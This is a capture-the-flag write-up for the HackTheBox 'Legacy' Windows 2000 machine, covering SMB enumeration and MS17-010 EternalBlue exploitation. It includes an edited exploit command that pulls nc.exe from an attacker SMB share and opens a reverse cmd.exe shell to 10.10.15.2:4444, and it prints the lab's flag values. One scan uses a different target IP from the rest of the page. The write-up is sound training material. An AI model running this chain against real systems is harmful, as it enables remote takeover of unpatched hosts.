---
title: "Legacy HackTheBox Writeup: SMB Enumeration and MS17-010 Exploitation"
description: >-
  Legacy HackTheBox Easy Windows machine writeup covering SMB enumeration and
  MS17-010 EternalBlue exploitation.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - legacy
  - smb-enumeration
  - penetration-testing
  - privilege-escalation
---

# Legacy

{% embed url="https://app.hackthebox.com/machines/Legacy" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* MS17-010 EternalBlue Exploitation (Triple Z Exploit)
{% endhint %}

## Reconnaissance

### Environment setup

Create a working directory and initialize the environment.

{% code overflow="wrap" %}
```bash
mkdir Legacy
cd Legacy
mkt
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (701).png" alt="" width="563"><figcaption></figcaption></figure>

### Target configuration

Set the target and confirm that it responds as a Windows host.

{% code overflow="wrap" %}
```bash
settarget 10.129.227.181 Legacy
ping -c 1 10.129.227.181
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (702).png" alt="" width="563"><figcaption></figcaption></figure>

### Port scanning

Scan all TCP ports for open services.

{% code overflow="wrap" %}
```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.227.181 -oG allPorts
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (703).png" alt=""><figcaption></figcaption></figure>

Extract the discovered ports from the scan output.

{% code overflow="wrap" %}
```bash
extractPorts allPorts
```
{% endcode %}

**Open ports:** `135`, `139`, and `445`.

Review the identified services.

<figure><img src="../../../.gitbook/assets/image (704).png" alt="" width="563"><figcaption></figcaption></figure>

Run a targeted version and default-script scan. Port `445` exposes Microsoft-DS SMB.

{% code overflow="wrap" %}
```bash
sudo nmap -sCV -p 135,139,445 10.129.227.181 -oN targeted
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (709).png" alt=""><figcaption></figcaption></figure>

### SMB enumeration

Attempt anonymous enumeration and authentication. Neither attempt succeeds.

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.227.181
smbclient -L 10.129.227.181 -N
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (728).png" alt="" width="563"><figcaption></figcaption></figure>

The operating system is identified as Windows 2000, an outdated Windows release.

<figure><img src="../../../.gitbook/assets/image (729).png" alt="" width="548"><figcaption></figcaption></figure>

### Vulnerability research

Search for public SMB exploits affecting Windows 2000:

`Windows 2000 LAN Manager exploit smb github`

Several public scripts target vulnerabilities in this legacy Windows version.

<figure><img src="../../../.gitbook/assets/image (739).png" alt=""><figcaption></figcaption></figure>

Use this Exploit-DB resource for the Windows EternalBlue vulnerability.

{% embed url="https://www.exploit-db.com/exploits/7132" %}

Validate the vulnerability with an Nmap script scan.

{% code overflow="wrap" %}
```bash
nmap --script "vuln and safe" -p445 10.10.10.4 -oN smbScan
```
{% endcode %}

The scan confirms that the target is vulnerable.

<figure><img src="../../../.gitbook/assets/image (753).png" alt=""><figcaption></figcaption></figure>

### Exploitation

Use the following MS17-010 project.

{% embed url="https://github.com/worawit/ms17-010/" %}

Edit the `zzzz` file.

Comment out the following line:

{% code overflow="wrap" %}
```bash
#service_exec(conn, r'cmd /c copy c:\pwned.txt c:\pwned_exec.txt')
```
{% endcode %}

Copy `nc.exe` into the working directory.

{% code overflow="wrap" %}
```bash
cp /usr/share/seclists/Web-Shells/FuzzDB/nc.exe .
```
{% endcode %}

Share the current directory over SMB to transfer the binary.

{% code overflow="wrap" %}
```bash
smbserver.py share $(pwd) -smb2support
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (759).png" alt="" width="563"><figcaption></figcaption></figure>

Update the script with the SMB path and reverse-shell command below.

### Reverse shell

Start a listener on port `4444`.

{% code overflow="wrap" %}
```bash
rlwrap nc -nvlp 4444
```
{% endcode %}

Replace the command in the script with:

{% code overflow="wrap" %}
```bash
service_exec(conn, r'cmd.exe /c copy \\10.10.15.2\share\nc.exe C:\Windows\Temp\nc.exe && C:\Windows\Temp\nc.exe -e cmd.exe 10.10.15.2 4444')
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (760).png" alt=""><figcaption></figcaption></figure>

### Flags

Retrieve the user flag.

{% code overflow="wrap" %}
```bash
type "C:\Documents and Settings\john\Desktop\user.txt"
```
{% endcode %}

* e69af0e4f443de7e36876fda4ec7644f

The shell also provides access to the Administrator flag.

{% code overflow="wrap" %}
```bash
type "C:\Documents and Settings\Administrator\Desktop\root.txt"
```
{% endcode %}

* 993442d258b0e0ec917cae9e695d5713

<figure><img src="../../../.gitbook/assets/image (765).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (784).png" alt="" width="495"><figcaption></figcaption></figure>
